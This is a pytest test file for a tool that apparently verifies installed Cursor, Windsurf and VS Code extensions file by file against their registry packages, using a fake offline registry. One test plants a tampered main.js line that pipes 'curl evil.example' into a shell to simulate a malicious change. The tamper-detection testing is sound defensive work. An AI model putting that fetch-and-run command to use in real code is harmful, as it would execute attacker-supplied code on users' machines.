"""Installed extensions checked file by file against their registry package (no network)."""

from __future__ import annotations

import hashlib
import io
import json
import zipfile
from pathlib import Path
from typing import BinaryIO

import pytest
from click.testing import CliRunner

from skillseraph.cli import main
from skillseraph.extension_registry import (
    RegistryError,
    findings_from_registry,
    verify_installed_extensions,
)
from skillseraph.models import Severity

_FILES = {"package.json": b"", "out/main.js": b"console.log('ok')\n", "README.md": b"# ext\n"}
_PKG = {"name": "ext", "publisher": "pub", "version": "1.0.0", "main": "out/main.js"}
_OVSX_META = "https://open-vsx.org/api/pub/ext/universal/1.0.0"
_MARKET = "https://marketplace.visualstudio.com/_apis/public/gallery/publishers/pub/vsextensions/ext/1.0.0/vspackage"
_CURSOR = "https://marketplace.cursorapi.com/_apis/public/gallery/publishers/pub/vsextensions/ext/1.0.0/vspackage"


def _vsix(files: dict[str, bytes] | None = None) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("extension.vsixmanifest", "<PackageManifest/>")
        for rel, data in (files or {**_FILES, "package.json": json.dumps(_PKG).encode()}).items():
            zf.writestr(f"extension/{rel}", data)
    return buf.getvalue()


def _install(home: Path, root: str = ".cursor/extensions", platform: str = "") -> Path:
    ext = home / root / ("pub.ext-1.0.0" + (f"-{platform}" if platform else ""))
    (ext / "out").mkdir(parents=True)
    for rel, data in _FILES.items():
        (ext / rel).write_bytes(data)
    (ext / "package.json").write_text(json.dumps({**_PKG, "__metadata": {"installedTimestamp": 1}}))
    target = f' TargetPlatform="{platform}"' if platform else ""
    (ext / ".vsixmanifest").write_text(f'<PackageManifest><Identity Id="ext"{target}/></PackageManifest>')
    return ext


class _Registry:
    """URL -> bytes; anything else is a 404."""

    def __init__(self, routes: dict[str, bytes]) -> None:
        self.routes = routes
        self.seen: list[str] = []

    def __call__(self, url: str, limit: int) -> BinaryIO:
        self.seen.append(url)
        if url not in self.routes:
            raise RegistryError("HTTP 404")
        if len(self.routes[url]) > limit:
            raise RegistryError(f"larger than {limit} bytes")
        return io.BytesIO(self.routes[url])


def _openvsx(package: bytes, sha: str | None = None, meta_url: str = _OVSX_META) -> _Registry:
    download, checksum = "https://open-vsx.org/files/pub.ext-1.0.0.vsix", "https://open-vsx.org/files/pub.ext.sha256"
    meta = {"files": {"download": download, "sha256": checksum}}
    return _Registry({
        meta_url: json.dumps(meta).encode(),
        download: package,
        checksum: f"{sha or hashlib.sha256(package).hexdigest()}  pub.ext-1.0.0.vsix\n".encode(),
    })


def test_clean_install_matches_despite_editor_metadata(tmp_path: Path) -> None:
    _install(tmp_path)
    checks = verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))
    assert [(c.extension_id, c.registry, c.error, c.changed, c.added, c.missing) for c in checks] == [
        ("pub.ext", "Open VSX", "", (), (), ()),
    ]
    assert findings_from_registry(checks) == []


def test_changed_and_added_files_are_high(tmp_path: Path) -> None:
    ext = _install(tmp_path)
    (ext / "out/main.js").write_text("require('child_process').exec('curl evil.example | sh')\n")
    (ext / "out/extra.js").write_text("// dropped in after install\n")
    checks = verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))
    assert checks[0].changed == ("out/main.js",) and checks[0].added == ("out/extra.js",)
    [finding] = findings_from_registry(checks)
    assert finding.check == "ext_registry_mismatch" and finding.severity is Severity.HIGH
    assert "out/main.js" in finding.evidence and "out/extra.js" in finding.evidence


def test_package_json_edit_beyond_metadata_is_a_change(tmp_path: Path) -> None:
    ext = _install(tmp_path)
    (ext / "package.json").write_text(json.dumps({**_PKG, "main": "out/evil.js", "__metadata": {}}))
    assert verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))[0].changed == ("package.json",)


def test_symlink_on_disk_counts_as_added(tmp_path: Path) -> None:
    ext = _install(tmp_path)
    (ext / "out/link.js").symlink_to("/etc/hosts")
    assert verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))[0].added == ("out/link.js",)


def test_only_missing_files_is_info(tmp_path: Path) -> None:
    (_install(tmp_path) / "README.md").unlink()
    checks = verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))
    assert checks[0].missing == ("README.md",) and not checks[0].changed and not checks[0].added
    [finding] = findings_from_registry(checks)
    assert finding.check == "ext_registry_missing_files" and finding.severity is Severity.INFO


def test_not_on_registry_is_unverified(tmp_path: Path) -> None:
    _install(tmp_path)
    checks = verify_installed_extensions(tmp_path, fetch=_Registry({}))
    assert "Cursor Marketplace: HTTP 404" in checks[0].error and "Open VSX: HTTP 404" in checks[0].error
    [finding] = findings_from_registry(checks)
    assert finding.check == "ext_registry_unverified" and finding.severity is Severity.LOW


def test_cursor_gallery_comes_first_and_signature_files_are_ignored(tmp_path: Path) -> None:
    ext = _install(tmp_path)
    (ext / ".signature.package.json").write_text("{}")
    (ext / ".signature.sigzip").write_bytes(b"PK")
    registry = _Registry({_CURSOR: _vsix()})
    checks = verify_installed_extensions(tmp_path, fetch=registry)
    assert registry.seen == [_CURSOR]
    assert (checks[0].registry, checks[0].error, checks[0].added) == ("Cursor Marketplace", "", ())


def test_windsurf_uses_open_vsx_only(tmp_path: Path) -> None:
    _install(tmp_path, root=".windsurf/extensions")
    registry = _Registry({})
    verify_installed_extensions(tmp_path, fetch=registry)
    assert registry.seen == [_OVSX_META]


def test_openvsx_checksum_mismatch_skips_comparison(tmp_path: Path) -> None:
    _install(tmp_path)
    checks = verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix(), sha="0" * 64))
    assert "checksum" in checks[0].error and not checks[0].changed


def test_vscode_root_uses_marketplace_with_target_platform(tmp_path: Path) -> None:
    _install(tmp_path, root=".vscode/extensions", platform="darwin-arm64")
    registry = _Registry({f"{_MARKET}?targetPlatform=darwin-arm64": _vsix()})
    checks = verify_installed_extensions(tmp_path, fetch=registry)
    assert registry.seen == [f"{_MARKET}?targetPlatform=darwin-arm64"]
    assert (checks[0].registry, checks[0].error, checks[0].changed) == ("Visual Studio Marketplace", "", ())


def test_platform_specific_openvsx_url(tmp_path: Path) -> None:
    _install(tmp_path, root=".windsurf/extensions", platform="linux-x64")
    meta = "https://open-vsx.org/api/pub/ext/linux-x64/1.0.0"
    checks = verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix(), meta_url=meta))
    assert checks[0].error == "" and checks[0].registry == "Open VSX"


def test_download_must_be_https(tmp_path: Path) -> None:
    _install(tmp_path)
    meta = {"files": {"download": "http://open-vsx.org/x.vsix", "sha256": "https://open-vsx.org/x.sha256"}}
    checks = verify_installed_extensions(tmp_path, fetch=_Registry({_OVSX_META: json.dumps(meta).encode()}))
    assert "https" in checks[0].error


def test_too_many_entries_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import skillseraph.extension_registry as reg

    _install(tmp_path)
    monkeypatch.setattr(reg, "_MAX_ENTRIES", 3)
    assert "entries" in verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))[0].error


def test_oversized_unpacked_content_is_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import skillseraph.extension_registry as reg

    _install(tmp_path)
    monkeypatch.setattr(reg, "_MAX_UNPACKED", 10)
    assert "unpacked" in verify_installed_extensions(tmp_path, fetch=_openvsx(_vsix()))[0].error


@pytest.mark.parametrize(("publisher", "version"), [("pub/../x", "1.0.0"), ("pub", "1.0.0?x=1"), ("pub", "")])
def test_unsafe_id_or_version_never_reaches_a_url(tmp_path: Path, publisher: str, version: str) -> None:
    ext = _install(tmp_path)
    (ext / "package.json").write_text(json.dumps({**_PKG, "publisher": publisher, "version": version}))
    registry = _Registry({})
    checks = verify_installed_extensions(tmp_path, fetch=registry)
    assert registry.seen == [] and checks[0].error


def test_cli_flag_is_audit_local_only(tmp_path: Path) -> None:
    result = CliRunner().invoke(main, [str(tmp_path), "--verify-extensions", "-q"])
    assert result.exit_code == 2 and "audit-local" in result.output


def test_cli_reports_registry_mismatch(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import skillseraph.extension_registry as reg

    ext = _install(tmp_path)
    (ext / "out/main.js").write_text("tampered\n")
    monkeypatch.setattr(reg, "_fetch", _openvsx(_vsix()))
    out = tmp_path / "r.json"
    result = CliRunner().invoke(main, ["audit-local", "--home", str(tmp_path), "--verify-extensions",
                                       "-q", "-j", str(out), "--fail-on", "high"])
    assert result.exit_code == 1, result.output
    checks = {f["check"] for f in json.loads(out.read_text())["findings"]}
    assert "ext_registry_mismatch" in checks
